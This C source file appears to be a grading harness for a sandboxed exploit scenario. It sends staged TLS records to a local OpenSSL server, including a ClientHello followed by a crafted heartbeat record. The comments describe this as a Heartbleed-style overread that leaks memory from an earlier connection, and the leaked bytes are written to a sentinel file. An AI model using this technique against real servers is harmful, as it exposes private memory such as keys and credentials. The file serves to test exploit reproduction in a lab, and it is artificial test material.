/* The P4 scenario client: sends the staged TLS transactions to the in-guest
 * s_server over the guest loopback and publishes the graded facts (serving
 * round-trip, reply sizes, and the heartbeat reply prefix) to the fixture
 * sentinel channel. Reads are poll-bounded; the sentinel content stays within
 * the 128-byte read bound. Built with -static by build_p4_openssl.py on the
 * runner, staged by transaction_images_p4, run by arm_daemon. */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/time.h>

/* Each transaction is one guest-loopback connection: connect, send, read with
 * a hard deadline. The files are the byte-exact host-defined transactions. */
static unsigned char buf[4096];

static int dial(void)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a;
    memset(&a, 0, sizeof a);
    a.sin_family = AF_INET;
    a.sin_port = htons(443);
    a.sin_addr.s_addr = htonl(0x7f000001);
    int ok = -1;
    for (int t = 0; t < 30 && ok < 0; t++) {
        if (connect(fd, (struct sockaddr *)&a, sizeof a) == 0) ok = 1;
        else usleep(200000);
    }
    if (ok < 0) { close(fd); return -1; }
    return fd;
}

static long drain_read(int fd, unsigned char *out, long cap, int idle_max)
{
    struct timeval tv = {0, 400000};
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    long total = 0;
    int idle = 0;
    while (total < cap && idle < idle_max) {
        long r = read(fd, out + total, cap - total);
        if (r > 0) { total += r; idle = 0; }
        else if (r == 0) break;
        else idle++;
    }
    return total;
}

static long send_recv(const char *path, unsigned char *out, long cap)
{
    FILE *f = fopen(path, "rb");
    if (!f) return -1;
    size_t n = fread(buf, 1, sizeof buf, f);
    fclose(f);
    int fd = dial();
    if (fd < 0) return -2;
    if (write(fd, buf, n) < 0) { close(fd); return -3; }
    struct timeval tv = {0, 400000};
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    long total = 0;
    int idle = 0;
    while (total < cap && idle < 5) {
        long r = read(fd, out + total, cap - total);
        if (r > 0) { total += r; idle = 0; }
        else if (r == 0) break;      /* server closed */
        else idle++;                 /* EAGAIN: stop after ~2s of silence */
    }
    close(fd);
    return total;
}


/* The heartbeat must ride BEHIND a completed ClientHello on the same
 * connection (a bare heartbeat as the first record is 'unknown protocol' at
 * the s23 layer), and the overread is a forward copy from the heartbeat's own
 * payload — so the marker is planted by the SEED hello deep in the record
 * buffer of the PREVIOUS connection (freed/reused for this one), beyond the
 * reach of this connection's own two records. */
static long hello_then_hb(const char *hello_path, const char *hb_path,
                          unsigned char *out, long cap)
{
    FILE *f = fopen(hello_path, "rb");
    if (!f) return -1;
    static unsigned char hb_buf[4096];
    size_t hn = fread(buf, 1, sizeof buf, f);
    fclose(f);
    f = fopen(hb_path, "rb");
    if (!f) return -1;
    size_t bn = fread(hb_buf, 1, sizeof hb_buf, f);
    fclose(f);
    int fd = dial();
    if (fd < 0) return -2;
    if (write(fd, buf, hn) < 0) { close(fd); return -3; }
    /* Drain the handshake flight so the heartbeat is seen as the next record. */
    (void)drain_read(fd, out, cap, 4);
    if (write(fd, hb_buf, bn) < 0) { close(fd); return -4; }
    long total = drain_read(fd, out, cap, 4);
    close(fd);
    return total;
}

int main(void)
{
    static unsigned char hello[4096], seed[4096], leak[8192];
    long n1 = send_recv("/etc/p4-hello.bin", hello, sizeof hello);
    long n2 = send_recv("/etc/p4-seed.bin", seed, sizeof seed);
    long n3 = hello_then_hb("/etc/p4-hello.bin", "/etc/p4-hb.bin", leak, sizeof leak);
    FILE *o = fopen("/scratch/rce-sentinel", "wb");
    if (!o) return 1;
    fprintf(o, "UP=%d N1=%ld N2=%ld N3=%ld\n",
            n1 > 0 ? 1 : 0, n1, n2, n3);
    long shown = n3 > 40 ? 40 : n3 < 0 ? 0 : n3;
    /* hard envelope: numbers(~26) + leak(40) + SRV(30) + labels stays < 128 */
    if (shown > 0) fwrite(leak, 1, shown, o);
    /* Publish the server's own stderr tail so a silent death is its words. */
    memset(buf, 0, sizeof buf);
    FILE *e = fopen("/scratch/srv.err", "rb");
    if (e) {
        size_t en = fread(buf, 1, sizeof buf - 1, e);
        fclose(e);
        long start = (long)en - 30; if (start < 0) start = 0;
        fprintf(o, "SRV=");
        fwrite(buf + start, 1, en - (size_t)start, o);
    }
    fclose(o);
    return 0;
}
